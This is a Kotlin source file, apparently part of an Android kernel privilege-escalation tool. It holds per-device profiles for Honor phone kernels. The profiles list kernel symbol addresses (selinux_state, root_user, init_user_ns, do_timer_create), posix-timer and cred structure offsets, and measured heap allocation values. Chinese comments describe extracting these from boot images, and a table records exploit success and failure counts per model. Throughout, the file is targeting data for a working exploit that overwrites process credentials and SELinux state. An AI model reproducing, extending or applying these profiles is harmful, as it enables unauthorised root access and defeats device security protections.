                "selinux_state" to 0xFFFFFFC0827E7A20uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0825723A0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082572128uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082573D38uL.toLong(),
                "init_groups" to 0xFFFFFFC082573868uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x19B950,
                taskAllocLow21 = 0x1D11D0,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BSN-N31 / 6.12.58-android16",
            prefix = "6.12.58-android16-6-g50d6c2424b3a-ab15726793-4k",
            models = listOf("BSN-N31"),
            release = "6.12.58-android16-6-g50d6c2424b3a-ab15726793-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080517770uL.toLong(),
                "selinux_state" to 0xFFFFFFC0827C6960uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082552360uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0825520E8uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082553CF8uL.toLong(),
                "init_groups" to 0xFFFFFFC082553828uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x1A8FD4,
                taskAllocLow21 = 0x1D1C40,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BSN-N51 / 6.12.58-android16",
            prefix = "6.12.58-android16-6-g09eda8c8505a-ab15950084-4k",
            models = listOf("BSN-N51"),
            release = "6.12.58-android16-6-g09eda8c8505a-ab15950084-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080517698uL.toLong(),
                "selinux_state" to 0xFFFFFFC0827C69A0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082552370uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0825520F8uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082553D08uL.toLong(),
                "init_groups" to 0xFFFFFFC082553838uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x19FDC4,
                taskAllocLow21 = 0x1D7440,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BVL-AN20HP / 6.1.128-android14 · 84f1d56",
            prefix = "6.1.128-android14-11-g84f1d56830ff",
            models = listOf("BVL-AN20HP"),
            release = "6.1.128-android14-11-g84f1d56830ff",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008445DD0uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A827FA8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A1F2C20uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A1F2990uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A1F44B0uL.toLong(),
                "init_groups" to 0xFFFFFFC00A1F3F40uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x3E244,
                taskAllocLow21 = 0xFBB14,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BVL-AN20HP / 6.1.128-android14 · d4936c4",
            prefix = "6.1.128-android14-11-gd4936c483bc7",
            models = listOf("BVL-AN20HP"),
            release = "6.1.128-android14-11-gd4936c483bc7",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0084460F0uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A827FA8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A1F2C20uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A1F2990uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A1F44B0uL.toLong(),
                "init_groups" to 0xFFFFFFC00A1F3F40uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x38D84,
                taskAllocLow21 = 0xE8BA8,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BVL-AN20HP / 6.1.99-android14",
            prefix = "6.1.99-android14-11-g7c11f5fcbcdb",
            models = listOf("BVL-AN20HP"),
            release = "6.1.99-android14-11-g7c11f5fcbcdb",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008452DE4uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A816FC8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A1E2420uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A1E2190uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A1E3CB0uL.toLong(),
                "init_groups" to 0xFFFFFFC00A1E3740uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x54400,
                taskAllocLow21 = 0x12018C,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BVL-N19 / 6.1.157-android14 · 3416ba8",
            prefix = "6.1.157-android14-11-g3416ba8f00e3-ab15314546",
            models = listOf("BVL-N19"),
            release = "6.1.157-android14-11-g3416ba8f00e3-ab15314546",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008192E1CuL.toLong(),
                "selinux_state" to 0xFFFFFFC00A25A420uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A030780uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0304F0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A032008uL.toLong(),
                "init_groups" to 0xFFFFFFC00A031AA0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xA8,
                credSiteLow21 = 0xE4F18,
                taskAllocLow21 = 0xAA13C,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BVL-N19 / 6.1.128-android14",
            prefix = "6.1.128-android14-11-g58deda01e47b-ab14263620",
            models = listOf("BVL-N19"),
            release = "6.1.128-android14-11-g58deda01e47b-ab14263620",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008191768uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A2283D0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A000740uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0004B0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A001FC8uL.toLong(),
                "init_groups" to 0xFFFFFFC00A001A60uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xA8,
                credSiteLow21 = 0xE44CC,
                taskAllocLow21 = 0xA972C,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BVL-N19 / 6.1.157-android14 · c7dd3fa",
            prefix = "6.1.157-android14-11-gc7dd3fa941b3-ab15371444",
            models = listOf("BVL-N19"),
            release = "6.1.157-android14-11-gc7dd3fa941b3-ab15371444",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0081931C8uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A25B820uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A030780uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0304F0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A032008uL.toLong(),
                "init_groups" to 0xFFFFFFC00A031AA0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xA8,
                credSiteLow21 = 0xE5044,
                taskAllocLow21 = 0xAA21C,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "CLE-AN00 / 6.1.128-android14",
            prefix = "6.1.128-android14-11-ge9da27488f45",
            models = listOf("CLE-AN00"),
            release = "6.1.128-android14-11-ge9da27488f45",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008381D50uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6DA9B0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B0998uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0B0708uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B2228uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B1CB8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x95FFC,
                taskAllocLow21 = 0xB88B0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "JDY-L43P / 6.6.118-android15",
            prefix = "6.6.118-android15-8-g8b54898e6705-4k",
            models = listOf("JDY-L43P"),
            release = "6.6.118-android15-8-g8b54898e6705-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC08046D618uL.toLong(),
                "selinux_state" to 0xFFFFFFC08248BFF0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC08224F330uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08224F0A0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082250E00uL.toLong(),
                "init_groups" to 0xFFFFFFC082250890uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xA8,
                credSiteLow21 = 0x3497C,
                taskAllocLow21 = 0x183CAC,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),





        Profile(
            name = "ROL-W00 / 6.1.157-android14",
            prefix = "6.1.157-android14-11-g325066eea80d",
            models = listOf("ROL-W00"),
            release = "6.1.157-android14-11-g325066eea80d",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC00858EB74uL.toLong(),
                "selinux_state" to 0xFFFFFFC00AC2F1B8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A5D0510uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00AA628B0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A5D0A88uL.toLong(),
                "init_groups" to 0xFFFFFFC00A5D05B8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x8C,
                credSiteLow21 = 0x160464,
                taskAllocLow21 = 0x58A50,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),


        Profile(
            name = "6.1.157-android14",
            prefix = "6.1.157-android14-11-g8ed20bdebf81",
            release = "6.1.157-android14-11-g8ed20bdebf81",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC00859FE58uL.toLong(),
                "selinux_state" to 0xFFFFFFC00AC2CDB8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A5D0510uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00AA626B0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A5D0A88uL.toLong(),
                "init_groups" to 0xFFFFFFC00A5D05B8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x8C,
                credSiteLow21 = 0x165878,
                taskAllocLow21 = 0x6B5C4,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "6.1.99-android14",
            prefix = "6.1.99-android14-11-gd6fcc757629f",
            release = "6.1.99-android14-11-gd6fcc757629f",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC00838AE50uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6D9A10uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B01D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0AFF48uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B1A68uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B14F8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0xE0CF4,
                taskAllocLow21 = 0x7EBF4,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "VKP-N39 / 6.6.118-android15",
            prefix = "6.6.118-android15-8-gc901ea41aa32-ab15981388-4k",
            models = listOf("VKP-N39"),
            release = "6.6.118-android15-8-gc901ea41aa32-ab15981388-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080195CA8uL.toLong(),
                "selinux_state" to 0xFFFFFFC08236A2E0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC08213F1E0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08213EF50uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082140CB0uL.toLong(),
                "init_groups" to 0xFFFFFFC082140740uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xA8,
                credSiteLow21 = 0xE4064,
                taskAllocLow21 = 0xAB93C,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "WKL-AN80 / 6.18.21-android17",
            prefix = "6.18.21-android17-5-g928d1bb4f1d7-abogki542339678-4k",
            models = listOf("WKL-AN80"),
            release = "6.18.21-android17-5-g928d1bb4f1d7-abogki542339678-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803DFFA4uL.toLong(),
                "selinux_state" to 0xFFFFFFC08299A6F0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082711390uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0827110E0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082712F08uL.toLong(),
                "init_groups" to 0xFFFFFFC082712A48uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x180, itimerNode = 0xE0, itimerHead = 0x100, itimerElist = 0x110,
                itimerFiring = 0x120, itimerHandling = 0x128,
                taskCred = 0x908, taskComm = 0x918,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x147378,
                taskAllocLow21 = 0x246A8,
                taskAllocBytes = 0x1280,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "WKL-N59 / 6.18.21-android17",
            prefix = "6.18.21-android17-5-g52885947a517-ab16374447-4k",
            models = listOf("WKL-N59"),
            release = "6.18.21-android17-5-g52885947a517-ab16374447-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803DA2C4uL.toLong(),
                "selinux_state" to 0xFFFFFFC082999630uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082711388uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0827110D8uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082712F08uL.toLong(),
                "init_groups" to 0xFFFFFFC082712A48uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x180, itimerNode = 0xE0, itimerHead = 0x100, itimerElist = 0x110,
                itimerFiring = 0x120, itimerHandling = 0x128,
                taskCred = 0x908, taskComm = 0x918,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x153520,
                taskAllocLow21 = 0x1564C,
                taskAllocBytes = 0x1280,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),

        // 是本地真实固件镜像，由 BatchProfileGenTest 静态反解出来（无 .BTF 依赖、call site 由 bl 算出）。
        Profile(
            name = "fw135 6.6.89-android15-8 / 固件 boot.img",
            prefix = "6.6.89-android15-8-g082e5a98dac1",
            release = "6.6.89-android15-8-g082e5a98dac1-abogki463734347-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803985E4uL.toLong(),
                "selinux_state" to 0xFFFFFFC082396FD8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08214AE08uL.toLong(),
                "root_user" to 0xFFFFFFC08216F130uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08216EEA0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082170C00uL.toLong(),
                "init_groups" to 0xFFFFFFC082170690uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x64F08,
                taskAllocLow21 = 0x607FC,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
            bootSha256 = "d8bc330a0c9cfc94eb480ec6b9b2e4da6148c9a2f30c907742387eaaef7c0499",
            provenance = "D:/fw135/boot.img（ANDROID! v4 头、kernel_size=17,791,162、raw Image 未压缩）静态反解；未真机标定",
        ),
        // ---- 9.541：用户 boot 补齐标定锚点表（4 颗，精确 kallsyms 7 符号 + 同族 offsets 近似）----
        Profile(
            name = "AAK-AN00 / 6.6.139-android15-8 (boot.img)",
            prefix = "6.6.139-android15-8-g160d27909d27",
            models = listOf("AAK-AN00"),
            release = "6.6.139-android15-8-g160d27909d27-abogki586174352-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803CD564uL.toLong(),
                "selinux_state" to 0xFFFFFFC0823DB420uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08218AC0CuL.toLong(),
                "root_user" to 0xFFFFFFC0821AF028uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0821AED98uL.toLong(),
                "init_ucounts" to 0xFFFFFFC0821B0AF8uL.toLong(),
                "init_groups" to 0xFFFFFFC0821B0588uL.toLong(),
            ),
            offsets = Baseline.offsets,
            measured = Measured(),
            bootSha256 = "978916a368013424f935fd90e1aeee6fd21ea9ead7dd97a2cf1d4f306a3814d9",
            provenance = "9.541 静态反解 kallsyms 提取 7 符号；code-site offsets 按同族模板近似，未真机标定",
        ),

        Profile(
            name = "boot(6) / 6.6.30-android15-8",
            prefix = "6.6.30-android15-8-g1717db422626",
            release = "6.6.30-android15-8-g1717db422626-abogki388572729-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC08036DC7CuL.toLong(),
                "selinux_state" to 0xFFFFFFC08232AC58uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC0820E9E08uL.toLong(),
                "root_user" to 0xFFFFFFC08210D9D0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08210D740uL.toLong(),
                "init_ucounts" to 0xFFFFFFC08210F4A0uL.toLong(),
                "init_groups" to 0xFFFFFFC08210EF30uL.toLong(),
            ),
            offsets = Baseline.offsets,
            measured = Measured(),
            bootSha256 = "594276a47ea4c516f85f02a7da790b88abb91c1a5e43f128ddc116b5149c7bdc",
            provenance = "9.541 静态反解 kallsyms 提取 7 符号；code-site offsets 按同族模板近似，未真机标定",
        ),

        Profile(
            name = "boot(6) / 6.1.128-android14-11",
            prefix = "6.1.128-android14-11-gdb3dc12cc397",
            release = "6.1.128-android14-11-gdb3dc12cc397",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083BEA84uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A7480E8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A0FAE08uL.toLong(),
                "root_user" to 0xFFFFFFC00A120898uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A120608uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A122120uL.toLong(),
                "init_groups" to 0xFFFFFFC00A121BB8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x3E244,
                taskAllocLow21 = 0xFBB14,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
            bootSha256 = "fa9bd27a497c9e6a811a45291ab33b714c92b4f73630dd490b2ef51340f125ca",
            provenance = "9.541 静态反解 kallsyms 提取 7 符号；code-site offsets 按同族模板近似，未真机标定",
        ),

        Profile(
            name = "荣耀GT / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-g08de1e2b38ba",
            release = "6.1.157-android14-11-g08de1e2b38ba",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083C0E50uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6FDE00uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A0AAE0CuL.toLong(),
                "root_user" to 0xFFFFFFC00A0D09D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0D0748uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0D2268uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0D1CF8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x8DE68,
                taskAllocLow21 = 0x1971D4,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
            bootSha256 = "76afb729d5383aec12b6d47e3c2257cdfa74aff67dd41203e4812c750cda2557",
            provenance = "9.541 静态反解 kallsyms 提取 7 符号；code-site offsets 按同族模板近似，未真机标定",
        ),

    )

    /**
     * 内核版本排序键：release 的 "a.b.c" 前缀 → a*1_000_000 + b*1_000 + c，
     * 于是 6.12.58 > 6.6.118 > 6.6.89 > 6.1.157 > 6.1.128。
     * 解析不出来的（release 为空 / 非数字）排到最末，不参与版本比较。
     */
    private fun kernelRank(release: String): Long {
        val parts = release.substringBefore('-').split('.')
        fun p(i: Int): Long = parts.getOrNull(i)?.toLongOrNull() ?: 0L
        return p(0) * 1_000_000L + p(1) * 1_000L + p(2)
    }

    /**
     * 全部内置内核档案 = 本地标定出来的 + 额外档案拼出来的（ServerProfiles 那批）。
     * 后者没有 BTF 也能成立，因为偏移与 call site 都随档案下发。
     *
     * 展示顺序（「已适配的内核」页直接按这个顺序铺）：内核版本从高到低，
     * 同版本再按 release 全串、再按档案名，保证每次展开顺序都是确定的。
     */
    val PROFILES: List<Profile> = (BUILTIN_PROFILES + ServerProfiles.list)
        .sortedWith(
            compareByDescending<Profile> { kernelRank(it.release) }
                .thenBy { it.release }
                .thenBy { it.name }
        )

data class Known(
        val model: String,
        val release: String,
        val short: String,
        val kernelSha: String,
        val tag: String,
        val success: Int,
        val failure: Int,
        val verified: Boolean,
    )

    val KNOWN: List<Known> = listOf(
        Known("AAK-AN00", "6.6.118-android15-8-gf17133276a57-abogki518694926-4k", "6.6.118-android15-8", "e8ce5dbf904e", "AAK-AN00_6.6.118-android15-8", 2, 1, true),
        Known("AMG-AN00", "6.1.157-android14-11-g2646292297b1", "6.1.157-android14-11", "84de5b000c4e", "AMG-AN00_6.1.157-android14-11", 20, 12, true),
